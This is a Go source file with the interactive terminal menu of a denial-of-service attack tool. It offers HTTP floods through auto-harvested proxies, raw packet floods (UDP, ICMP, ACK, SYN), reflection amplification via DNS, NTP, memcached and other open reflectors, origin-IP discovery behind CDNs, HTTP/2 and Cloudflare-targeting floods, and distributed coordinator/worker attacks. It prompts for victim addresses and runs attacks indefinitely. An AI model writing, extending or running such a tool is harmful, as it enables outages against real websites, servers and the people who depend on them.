// Cr. Vanterion
package main

import (
	"context"
	"fmt"
	"strings"

	"ddostool/internal/amp"
	"ddostool/internal/flood"
	"ddostool/internal/preset"
	"ddostool/internal/raw"
	"ddostool/internal/stats"
	"ddostool/internal/util"
)

func menuLoop() {
	if !hasInteractiveTTY() {
		banner()
		fmt.Println(clr(RED, "  [!] interactive menu requires a TTY"))
		fmt.Println(clr(GRY, "      Docker:  docker run -it --rm ddostool"))
		fmt.Println(clr(GRY, "      or pass a command directly:"))
		fmt.Println(clr(GRY, "        docker run --rm ddostool nuke 203.0.113.5 80 --mode final --yes"))
		return
	}
	for {
		if stdinEOF {
			return
		}
		choice := mainMenuScreen()
		if stdinEOF {
			return
		}
		if choice == "" {
			continue
		}
		switch choice {
		case "m", "M", "preset", "p":
			screenPresetGlobal()
		case "1":
			screenFlood()
		case "2":
			screenRaw("udp")
		case "3":
			screenRaw("icmp")
		case "4":
			screenRaw("ack")
		case "5":
			screenRaw("stomp")
		case "6":
			screenRaw("tcpsyn")
		case "7":
			screenAmp()
		case "8":
			screenScan()
		case "9":
			screenHarvest()
		case "10":
			screenOrigin()
		case "11":
			screenH2()
		case "12":
			screenVSE()
		case "13":
			screenCF()
		case "14":
			screenNuke()
		case "15":
			screenNukeSuper()
		case "16":
			screenDistributed()
		case "17":
			screenWorker()
		}
	}
}

func buildMenuRow(items [][2]string) string {
	row := ""
	for _, it := range items {
		row += fmt.Sprintf(" %2s) %-13s", it[0], it[1])
	}
	return row
}

func mainMenuScreen() string {
	clearScreen()
	fmt.Println()
	boxTop()
	boxTitle("DDOSTOOL | terminal multi-tool | Cr. Vanterion")
	boxMid()
	rows := [][][2]string{
		{{"1", "flood"}, {"2", "udp"}, {"3", "icmp"}},
		{{"4", "ack"}, {"5", "stomp"}, {"6", "tcpsyn"}},
		{{"7", "amp"}, {"8", "scan"}, {"9", "harvest"}},
		{{"10", "origin"}, {"11", "h2"}, {"12", "vse"}},
		{{"13", "cf"}, {"14", "nuke"}, {"15", "nuke-ultra"}},
		{{"16", "distributed"}, {"17", "worker"}},
	}
	for _, r := range rows {
		boxRow(buildMenuRow(r))
	}
	boxMid()
	boxRow("  M) change preset    |    Alt+F4 = exit")
	boxBottom()
	fmt.Println()
	fmt.Printf("  %s %s  %s\n", clr(GRY, "preset:"),
		clr(CYN, B+preset.Current.Name),
		clr(GRY, "("+preset.Current.String()+")"))
	fmt.Println()
	fmt.Println(clr(GRY, "  runs forever until Alt+F4"))
	fmt.Println()
	return ask("select: ")
}

func screenPreset(mode, step string) string {
	screenHeader(mode, step)
	boxTop()
	boxRow("  1) save      2) mid       3) high")
	boxRow("  4) final     5) super     6) ultra")
	boxBottom()
	fmt.Println()
	screenBackHint()
	c := ask("level [1-6]: ")
	switch strings.ToLower(c) {
	case "1", "save":
		return "save"
	case "2", "mid", "medium":
		return "mid"
	case "3", "high":
		return "high"
	case "4", "final", "max":
		return "final"
	case "5", "super":
		return "super"
	case "6", "ultra":
		return "ultra"
	}
	return ""
}

func screenPresetGlobal() {
	p := screenPreset("PRESET", "change default power level")
	if p == "" {
		return
	}
	preset.Set(p)
	screenHeader("PRESET", "changed")
	fmt.Printf("  %s %s %s\n", clr(GRN, "✓"), clr(WHT, "now:"), clr(CYN, B+preset.Current.Name))
	fmt.Println(clr(GRY, "  "+preset.Current.String()))
	waitEnter()
}

func attackInfinite(name string, st *stats.Job, fn func(context.Context, *stats.Job) error) {
	screenHeader(name, "running — Alt+F4 to stop")
	runWithProgress(name, st, 0, fn)
	waitEnter()
}

func ensureProxies(stepName string) ([]string, bool) {
	lines := util.LoadLines("proxy.txt")
	if len(lines) > 0 {
		return lines, true
	}
	screenHeader(stepName, "auto-harvesting proxies")
	fmt.Println("  " + clr(YLW, "⚠ proxy.txt missing or empty"))
	fmt.Println("  " + clr(GRY, "auto-harvest: fetch → tcp-filter → http-test → proxy.txt"))
	fmt.Println("  " + clr(GRY, "~10-15s  ·  ~200 working proxies expected"))
	fmt.Println()
	runWithProgress("auto-harvest", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
		return harvestRun(ctx, "proxy.txt", st)
	})
	lines = util.LoadLines("proxy.txt")
	if len(lines) == 0 {
		screenHeader(stepName, "error")
		fmt.Println("  " + clr(RED, "✗ auto-harvest found 0 working proxies"))
		fmt.Println("  " + clr(GRY, "  try again later or add proxies manually to proxy.txt"))
		waitEnter()
		return nil, false
	}
	screenHeader(stepName, "auto-harvest done")
	fmt.Printf("  %s %s %s\n", clr(GRN, "✓"), clr(WHT, "proxies:"),
		clr(CYN, fmt.Sprintf("%d", len(lines))))
	fmt.Println(clr(GRY, "  saved → proxy.txt"))
	waitEnter()
	return lines, true
}

func screenFlood() {
	screenHeader("FLOOD", "step 1/2 — target URL")
	screenBackHint()
	url := ask("url (e.g. http://target/): ")
	if stdinEOF || url == "" {
		return
	}

	p := screenPreset("FLOOD", "step 2/2 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	if !confirmScreen("FLOOD", [][2]string{
		{"Target", url},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
		{"Proxy", "proxy.txt (auto-harvest if empty)"},
	}) {
		return
	}

	rawLines, ok := ensureProxies("FLOOD")
	if !ok {
		return
	}
	r := flood.NewRunner(url, rawLines)
	if len(r.Proxies) == 0 {
		screenHeader("FLOOD", "error")
		fmt.Println("  " + clr(RED, "✗ no valid proxies after parsing"))
		waitEnter()
		return
	}
	attackInfinite("FLOOD", &stats.Job{}, r.Run)
}

func screenRaw(mode string) {
	title := strings.ToUpper(mode)
	screenHeader(title, "step 1/3 — target ip")
	screenBackHint()
	ip := ask("target ip: ")
	if stdinEOF || ip == "" {
		return
	}

	screenHeader(title, "step 2/3 — port")
	port := askInt("target port [80]: ", 80)

	p := screenPreset(title, "step 3/3 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	if !confirmScreen(title, [][2]string{
		{"Target", fmt.Sprintf("%s:%d", ip, port)},
		{"Mode", mode},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}

	thr := preset.Current.Threads
	if mode == "stomp" {
		thr *= 2
	}
	attackInfinite(title, &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return raw.RunAttack(ctx, mode, ip, port, 0, thr, st)
	})
}

func screenAmp() {
	screenHeader("AMP", "step 1/4 — vector")
	fmt.Println(clr(GRY, "  dns | ntp | memcached | cldap | ssdp | chargen"))
	screenBackHint()
	vec := ask("vector [dns]: ")
	if stdinEOF {
		return
	}
	if vec == "" {
		vec = "dns"
	}

	screenHeader("AMP", "step 2/4 — reflector file")
	refl := ask("reflector file [" + vec + "_open.txt]: ")
	if stdinEOF {
		return
	}
	if refl == "" {
		refl = vec + "_open.txt"
	}

	screenHeader("AMP", "step 3/4 — victim ip")
	victim := ask("victim ip: ")
	if stdinEOF || victim == "" {
		return
	}

	p := screenPreset("AMP", "step 4/4 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	if !confirmScreen("AMP", [][2]string{
		{"Vector", vec},
		{"Reflectors", refl},
		{"Victim", victim},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}

	reflLines := util.LoadLines(refl)
	if len(reflLines) == 0 {
		screenHeader("AMP", "error")
		fmt.Println("  " + clr(RED, "✗ reflector file empty: "+refl))
		fmt.Println("  " + clr(GRY, "  run scan first: ddos scan "+vec+" --count 20 --out "+refl))
		waitEnter()
		return
	}
	thr := preset.Current.Threads
	attackInfinite("AMP-"+vec, &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return amp.Run(ctx, vec, reflLines, victim, 0, thr, st)
	})
}

func screenScan() {
	screenHeader("SCAN", "step 1/3 — vector")
	fmt.Println(clr(GRY, "  dns | ntp | memcached | cldap | ssdp | chargen"))
	screenBackHint()
	vec := ask("vector [dns]: ")
	if stdinEOF {
		return
	}
	if vec == "" {
		vec = "dns"
	}

	screenHeader("SCAN", "step 2/3 — count")
	count := askInt("count [20]: ", 20)

	screenHeader("SCAN", "step 3/3 — output file")
	out := ask("out file [" + vec + "_open.txt]: ")
	if stdinEOF {
		return
	}
	if out == "" {
		out = vec + "_open.txt"
	}

	if !confirmScreen("SCAN", [][2]string{
		{"Vector", vec},
		{"Count", fmt.Sprintf("%d", count)},
		{"Output", out},
	}) {
		return
	}

	screenHeader("SCAN", "running")
	runWithProgress("SCAN-"+vec, &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
		return amp.Scan(ctx, vec, count, out, st)
	})
	waitEnter()
}

func screenHarvest() {
	screenHeader("HARVEST", "scrape global proxies → proxy.txt")
	screenBackHint()
	out := ask("out file [proxy.txt]: ")
	if stdinEOF {
		return
	}
	if out == "" {
		out = "proxy.txt"
	}
	if !confirmScreen("HARVEST", [][2]string{
		{"Output", out},
		{"Sources", "14 global proxy lists"},
	}) {
		return
	}

	screenHeader("HARVEST", "running")
	runWithProgress("HARVEST", &stats.Job{}, 0, func(ctx context.Context, st *stats.Job) error {
		return harvestRun(ctx, out, st)
	})
	waitEnter()
}

func screenOrigin() {
	screenHeader("ORIGIN", "step 1/3 — domain")
	screenBackHint()
	domain := ask("domain: ")
	if stdinEOF || domain == "" {
		return
	}

	screenHeader("ORIGIN", "step 2/3 — chain amp?")
	fireAmp := false
	if a := strings.ToLower(ask("chain amp after? [y/N]: ")); a == "y" || a == "yes" {
		fireAmp = true
	}
	if stdinEOF {
		return
	}

	vec := "memcached"
	if fireAmp {
		screenHeader("ORIGIN", "vector")
		v := ask("vector [memcached]: ")
		if v != "" {
			vec = v
		}
	}

	p := screenPreset("ORIGIN", "step 3/3 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	fields := [][2]string{
		{"Domain", domain},
		{"Chain amp", fmt.Sprintf("%v", fireAmp)},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}
	if fireAmp {
		fields = append(fields, [2]string{"Vector", vec})
	}
	if !confirmScreen("ORIGIN", fields) {
		return
	}

	reflFile := vec + "_open.txt"
	thr := preset.Current.Threads
	attackInfinite("ORIGIN", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return originRun(ctx, domain, vec, reflFile, 0, thr, fireAmp, st)
	})
}

func screenH2() {
	screenHeader("H2", "step 1/2 — host")
	screenBackHint()
	host := ask("host: ")
	if stdinEOF || host == "" {
		return
	}

	screenHeader("H2", "step 2/2 — port")
	port := ask("port [443]: ")
	if port == "" {
		port = "443"
	}

	p := screenPreset("H2", "power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	if !confirmScreen("H2", [][2]string{
		{"Host", host},
		{"Port", port},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}

	attackInfinite("H2", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return h2Run(ctx, host, port, 0, st)
	})
}

func screenVSE() {
	screenHeader("VSE", "step 1/2 — ip")
	screenBackHint()
	ip := ask("ip: ")
	if stdinEOF || ip == "" {
		return
	}

	screenHeader("VSE", "step 2/2 — port")
	port := ask("port [27015]: ")
	if port == "" {
		port = "27015"
	}

	if !confirmScreen("VSE", [][2]string{
		{"Target", ip + ":" + port},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}

	attackInfinite("VSE", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return vseRun(ctx, ip, port, st)
	})
}

func screenCF() {
	screenHeader("CF", "URL")
	screenBackHint()
	url := ask("url: ")
	if stdinEOF || url == "" {
		return
	}
	if !confirmScreen("CF", [][2]string{
		{"URL", url},
		{"Duration", "∞ (until Alt+F4)"},
	}) {
		return
	}
	attackInfinite("CF", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return cfRun(ctx, url, st)
	})
}

func screenNuke() {
	screenHeader("NUKE", "step 1/3 — target")
	screenBackHint()
	target := ask("target (url or ip): ")
	if stdinEOF || target == "" {
		return
	}

	screenHeader("NUKE", "step 2/3 — port")
	port := askInt("port [80]: ", 80)

	p := screenPreset("NUKE", "step 3/3 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	fields := [][2]string{
		{"Target", target},
		{"Port", fmt.Sprintf("%d", port)},
		{"Preset", p},
		{"Duration", "∞ (until Alt+F4)"},
	}
	if isIPAddr(target) {
		fields = append(fields, [2]string{"Plan", "raw×4 + amp"})
	} else {
		plan := "flood + origin→amp"
		if port == 443 {
			plan = "flood + h2 + origin→amp"
		}
		fields = append(fields, [2]string{"Plan", plan})
		fields = append(fields, [2]string{"Proxy", "auto-harvest if proxy.txt empty"})
	}

	if !confirmScreen("NUKE", fields) {
		return
	}

	if !isIPAddr(target) {
		if _, ok := ensureProxies("NUKE"); !ok {
			return
		}
	}

	attackInfinite("NUKE", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return runNuke(ctx, target, port, 0, st)
	})
}

func screenNukeSuper() {
	screenHeader("NUKE-ULTRA", "step 1/3 — target")
	screenBackHint()
	target := ask("target (url or ip): ")
	if stdinEOF || target == "" {
		return
	}

	screenHeader("NUKE-ULTRA", "step 2/3 — port")
	port := askInt("port [80]: ", 80)

	p := screenPreset("NUKE-ULTRA", "step 3/3 — power level")
	if stdinEOF || p == "" {
		return
	}
	preset.Set(p)

	fields := [][2]string{
		{"Target", target},
		{"Port", fmt.Sprintf("%d", port)},
		{"Preset", p},
		{"Plan", "6 raw + all amp vectors"},
		{"Duration", "∞ (until Alt+F4)"},
	}
	if !isIPAddr(target) {
		fields = append(fields, [2]string{"Proxy", "auto-harvest if proxy.txt empty"})
	}

	if !confirmScreen("NUKE-ULTRA", fields) {
		return
	}

	if !isIPAddr(target) {
		if _, ok := ensureProxies("NUKE-ULTRA"); !ok {
			return
		}
	}

	attackInfinite("NUKE-ULTRA", &stats.Job{}, func(ctx context.Context, st *stats.Job) error {
		return runNukeSuper(ctx, target, port, 0, st)
	})
}

func screenWorker() {
	screenHeader("WORKER", "join coordinator")
	screenBackHint()
	addr := ask("coordinator addr (ip:port): ")
	if stdinEOF || addr == "" {
		return
	}
	if !confirmScreen("WORKER", [][2]string{{"Coordinator", addr}}) {
		return
	}
	if err := runWorkerCLI(addr); err != nil {
		screenHeader("WORKER", "error")
		fmt.Println("  " + clr(RED, "✗ "+err.Error()))
		waitEnter()
	}
}
